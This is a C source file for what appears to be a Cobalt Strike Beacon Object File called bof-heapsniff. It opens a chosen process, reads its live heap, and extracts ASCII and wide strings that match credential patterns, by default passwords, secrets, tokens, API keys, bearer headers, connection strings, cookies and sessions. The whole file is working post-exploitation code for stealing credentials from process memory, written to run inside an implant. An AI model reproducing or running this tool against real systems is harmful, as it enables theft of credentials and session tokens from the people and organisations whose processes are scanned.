/*
 * bof-heapsniff <pid> [patterns] [max]                (pid 0 = current)
 *
 * Scan live heap blocks for credential/URL/token-like strings.  Patterns
 * are comma/semicolon/pipe separated and support '*' (any run), '?' or '.'
 * (one character), and optional '^' / '$' anchors.  This is the live-memory
 * counterpart of bof-findcreds.
 */
#include "beacon.h"
#include "bofdefs.h"
#include "helpers.h"
#include "heaphelp.h"

typedef struct {
    HANDLE hp;
    char patterns[1024];
    int max;
    int hits;
    int blocks;
} sniff_ctx;

static int hit_cb(ULONG_PTR addr, const char *text, void *vctx)
{
    sniff_ctx *c = (sniff_ctx *)vctx;
    if (c->hits >= c->max) return 0;
    BeaconPrintf(CALLBACK_OUTPUT, "  0x%016llx  %s\n",
                 (unsigned long long)addr, text);
    c->hits++;
    return 1;
}

static int block_cb(ULONG_PTR addr, SIZE_T size, DWORD flags, void *vctx)
{
    sniff_ctx *c = (sniff_ctx *)vctx;
    unsigned char buf[65536];
    SIZE_T off = 0;

    (void)flags;
    c->blocks++;
    if (c->hits >= c->max) return 1;
    while (off < size && c->hits < c->max) {
        DWORD want = (DWORD)((size - off) > sizeof(buf) ? sizeof(buf) : (size - off));
        int got = bof_read_proc(c->hp, (unsigned long long)(addr + off), buf, want);
        if (got > 0) {
            int i;
            for (i = 0; i < got && c->hits < c->max; ) {
                int start;
                while (i < got && !bof_ascii(buf[i])) i++;
                start = i;
                while (i < got && bof_ascii(buf[i])) i++;
                if (i - start >= 4) {
                    char tmp[2048];
                    int n = i - start;
                    if (n > (int)sizeof(tmp) - 1) n = sizeof(tmp) - 1;
                    bof_memcpy(tmp, buf + start, n);
                    tmp[n] = 0;
                    if (bof_patterns_match(tmp, c->patterns))
                        hit_cb(addr + start, tmp, c);
                }
            }
            if (c->hits < c->max) {
                int i;
                for (i = 0; i + 1 < got && c->hits < c->max; ) {
                    int start;
                    while (i + 1 < got &&
                           !(bof_ascii(buf[i]) && buf[i + 1] == 0)) i += 2;
                    start = i;
                    while (i + 1 < got && bof_ascii(buf[i]) && buf[i + 1] == 0)
                        i += 2;
                    if ((i - start) / 2 >= 4) {
                        char tmp[2048];
                        int j, n = (i - start) / 2;
                        if (n > (int)sizeof(tmp) - 1) n = sizeof(tmp) - 1;
                        for (j = 0; j < n; j++) tmp[j] = (char)buf[start + j * 2];
                        tmp[n] = 0;
                        if (bof_patterns_match(tmp, c->patterns))
                            hit_cb(addr + start, tmp, c);
                    }
                }
            }
        }
        if (got <= 0) break;
        off += (SIZE_T)got;
        if (got < (int)want) break;
    }
    return c->hits >= c->max;
}

void go(char *args, int alen)
{
    datap parser;
    int pid, max = 100;
    char *patterns;
    int plen;
    sniff_ctx ctx;

    BeaconDataParse(&parser, args, alen);
    pid = BeaconDataInt(&parser);
    patterns = BeaconDataExtract(&parser, &plen);
    max = BeaconDataInt(&parser);
    if (!patterns || !patterns[0])
        patterns = "password,passwd,secret,token,api_key,apikey,"
                   "authorization,bearer,connectionstring,connstr,cookie,session";
    if (max <= 0) max = 100;
    if (pid <= 0) {
        /* 0 means "the process this BOF is running in". */
        pid = (int)KERNEL32$GetCurrentProcessId();
    }

    bof_memzero(&ctx, sizeof(ctx));
    ctx.hp = KERNEL32$OpenProcess(PROCESS_QUERY_INFORMATION | PROCESS_VM_READ,
                                  FALSE, (DWORD)pid);
    if (!ctx.hp) {
        bof_error_win32("OpenProcess", KERNEL32$GetLastError(),
                        "heap reads need PROCESS_VM_READ");
        bof_error_num("pid", (unsigned long long)pid);
        return;
    }
    bof_strncpy(ctx.patterns, patterns, sizeof(ctx.patterns));
    ctx.max = max;

    BeaconPrintf(CALLBACK_OUTPUT, "================ heap sniff ================\n");
    BeaconPrintf(CALLBACK_OUTPUT, "[*] PID %d, patterns: %s\n", pid, ctx.patterns);
    bof_heap_blocks((DWORD)pid, block_cb, &ctx);
    KERNEL32$CloseHandle(ctx.hp);

    BeaconPrintf(CALLBACK_OUTPUT, "\n[*] %d hit(s) in %d block(s)%s\n",
                 ctx.hits, ctx.blocks,
                 ctx.hits >= max ? " (limit reached)" : "");
}
